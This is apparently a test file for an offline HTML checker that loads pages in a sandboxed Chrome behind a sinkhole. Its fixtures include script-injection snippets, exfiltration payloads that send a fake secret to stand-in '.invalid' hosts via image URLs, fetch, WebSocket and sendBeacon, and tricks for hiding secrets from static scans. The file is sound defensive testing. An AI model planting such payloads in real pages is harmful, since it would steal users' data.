// Every remote host here ends in ".invalid", which never resolves, and the browser under test can
// connect only to the sinkhole.
import assert from 'node:assert/strict'
import { join } from 'node:path'
import { test } from 'node:test'
import { pathToFileURL } from 'node:url'
import { withIsolatedChrome } from '../src/chrome.ts'
import { checkOffline, watchPage } from '../src/open-offline.ts'
import { PLANTED_SECRET, shadowTemplate } from '../src/planted.ts'
import type { Finding } from '../src/scan.ts'
import { startSinkhole } from '../src/sinkhole.ts'
import {
  assertFound,
  BROWSER_TEST,
  framed,
  isBrowserFinding,
  page,
  REFRESH,
  SECRETS,
  saved,
  scratchPages,
} from './offline-helpers.ts'

const { folder: scratch, check } = scratchPages()

const closedRoot = (content: string) => shadowTemplate(content, 'closed')

const SCRIPT_PLACES = {
  'in a script element': '<script>1</script>',
  'in an event handler': '<img src="data:," onerror="1">',
  'in a javascript: frame address': '<iframe src="javascript:1"></iframe>',
  'in a frame without a sandbox': '<iframe srcdoc="<script>1</script>"></iframe>',
  'in a data: SVG object':
    '<object data="data:image/svg+xml,<svg xmlns=%27http://www.w3.org/2000/svg%27><script>1</script></svg>"></object>',
  'in a handler under a select element':
    '<select><div><img src="data:," onerror="1"></div></select>',
  'in a handler in a closed shadow root': closedRoot('<img src="data:," onerror="1">'),
  'that does not parse': '<script>(</script>',
  'that stops for a debugger': '<script>debugger</script>',
  "that takes the address of Chrome's error page":
    '<script>1\n//# sourceURL=chrome-error://x</script>',
}

for (const [place, html] of Object.entries(SCRIPT_PLACES)) {
  test(`a script ${place} fails the browser run`, BROWSER_TEST, async () => {
    assertFound(await check(page(html, '')), 'browser script', 'a script from')
  })
}

const ranScripts = (found: Finding[]) => found.filter(({ where }) => where === 'browser script')

test('a script that does not run is left to the policy and the scan', BROWSER_TEST, async () => {
  const scriptAndHandler = '<script>1</script><img src="data:," onerror="1">'
  for (const html of [
    page(scriptAndHandler),
    framed(scriptAndHandler, '', ''),
    page('<a href="javascript:1">x</a>', ''),
  ]) {
    const found = await check(html)
    assert.deepEqual(ranScripts(found), [])
    assert.ok(found.some((finding) => finding.kind === 'script' && !isBrowserFinding(finding)))
  }
})

test("the scripts of Chrome's own error page are not the file's", BROWSER_TEST, async () => {
  const found = await check(page('', REFRESH))
  assertFound(found, 'sinkhole', 'inner.invalid:80')
  assert.deepEqual(ranScripts(found), [])
})

const searched = (html: string) => check(html, { secrets: SECRETS })
// None of these writes the secret where the static scan can read it whole.
const BACK_TO_FRONT = [...PLANTED_SECRET].reverse().join('')
const SHOWN_SECRETS = {
  'in content that CSS puts together':
    '<style>p{--a:"FAKE-SECRET"}p::before{content:var(--a) "-not-a-password"}</style><p></p>',
  'in text that a script puts together':
    "<p></p><script>document.querySelector('p').append('FAKE-SECRET', '-not-a-password')</script>",
  'in the value a script gives an input':
    "<input><script>document.querySelector('input').value = ['FAKE-SECRET', 'not-a-password'].join('-')</script>",
  'in a closed shadow root': closedRoot(
    '<style>p::before{content:"FAKE-SECRET" var(--b)}p{--b:"-not-a-password"}</style><p></p>',
  ),
  'in a frame': `<iframe sandbox="" srcdoc="<style>p{--a:'FAKE-SECRET'}p::before{content:var(--a) '-not-a-password'}</style><p></p>"></iframe>`,
  'written back to front under a bidirectional override': `<bdo dir="rtl">${BACK_TO_FRONT}</bdo>`,
  'in letters that a reversed row puts in order': `<div style="display: flex; flex-direction: row-reverse">${[...BACK_TO_FRONT].map((letter) => `<span>${letter}</span>`).join('')}</div>`,
}

for (const [place, html] of Object.entries(SHOWN_SECRETS)) {
  test(`the browser run finds a secret ${place}`, BROWSER_TEST, async () => {
    const found = await searched(page(html, ''))
    assert.deepEqual(
      found.filter((finding) => finding.kind === 'secret' && !isBrowserFinding(finding)),
      [],
    )
    assertFound(found, 'browser page', 'secret 1')
  })
}

const ENCODED = PLANTED_SECRET.replaceAll('-', '%252D')
const REQUESTED_SECRETS = {
  'percent-encoded in an image address': `<img src="http://leak.invalid/?t=${ENCODED}">`,
  'in the fragment of an address': `<img src="http://leak.invalid/#${PLANTED_SECRET}">`,
  'in the address of a socket': `<script>new WebSocket('ws://socket.invalid/?t=' + ['FAKE', 'SECRET', 'not', 'a', 'password'].join('-'))</script>`,
  'in the body of a request':
    "<script>fetch('http://post.invalid/', { method: 'POST', body: ['FAKE-SECRET', 'not-a-password'].join('-') })</script>",
  'in a header of a request':
    "<script>fetch('http://head.invalid/', { headers: { 'x-token': ['FAKE-SECRET', 'not-a-password'].join('-') } })</script>",
  // The event of such a request names no body.
  'in a body sent as a blob':
    "<script>fetch('http://blob.invalid/', { method: 'POST', body: new Blob(['FAKE-SECRET', '-not-a-password']) })</script>",
  'in a body sent by a beacon':
    "<script>navigator.sendBeacon('http://beacon.invalid/', new Blob(['FAKE-SECRET', '-not-a-password']))</script>",
}

for (const [place, html] of Object.entries(REQUESTED_SECRETS)) {
  test(`the browser run finds a requested secret ${place}`, BROWSER_TEST, async () => {
    assertFound(await searched(page(html, '')), 'browser request', 'secret 1')
  })
}

test(
  'the browser run finds a secret in the name of a host it connects to',
  BROWSER_TEST,
  async () => {
    // A host name reaches the proxy in lower case, so the secret is written that way.
    const secret = 'made-up-host-secret'
    const hint = `<link rel="preconnect" href="https://${secret}.invalid">`
    assertFound(await check(page(hint, ''), { secrets: [secret] }), 'sinkhole', 'secret 1')
  },
)

test(
  'what the scan alone sees and what the browser alone sees are both returned',
  BROWSER_TEST,
  async () => {
    const hint = '<link rel="dns-prefetch" href="//lookup.invalid">'
    const found = await searched(page(SHOWN_SECRETS['in content that CSS puts together'], hint))
    assert.ok(
      found.some(
        (finding) => !isBrowserFinding(finding) && finding.detail.includes('dns-prefetch'),
      ),
    )
    assertFound(found, 'browser page', 'secret 1')
  },
)

test('the ISO-2022-JP file fails the check for its encoding', BROWSER_TEST, async () => {
  const found = await checkOffline(saved('faulty/unreadable.iso-2022-jp.html'))
  assert.ok(
    found.some(({ detail }) => detail === 'declared encoding iso-2022-jp'),
    JSON.stringify(found),
  )
})

// The scan fails this file for its declared encoding alone, so only the browser shows that the
// handler is one.
test('Chrome reads a handler in the ISO-2022-JP file', BROWSER_TEST, async () => {
  const url = pathToFileURL(saved('faulty/unreadable.iso-2022-jp.html')).href
  const sinkhole = await startSinkhole()
  try {
    const chromeOptions = { proxyPort: sinkhole.port, timeLimitMs: 60_000 }
    const { shown } = await withIsolatedChrome(chromeOptions, (devTools) =>
      watchPage(devTools, url, () => sinkhole.notPassedOn().length),
    )
    // An attribute's name and value are strings of their own; inside another value they are not.
    const strings = shown.map(({ text }) => text)
    assert.ok(strings.includes('onmouseover') && strings.includes('ran()'), JSON.stringify(strings))
  } finally {
    await sinkhole.close()
  }
})

test('an empty secret is refused before a browser starts', async () => {
  // A browser started under a folder that is not there would fail first, with another error.
  const options = { secrets: [''], tempRoot: join(scratch(), 'absent') }
  await assert.rejects(check(page(''), options), /empty secret/)
})
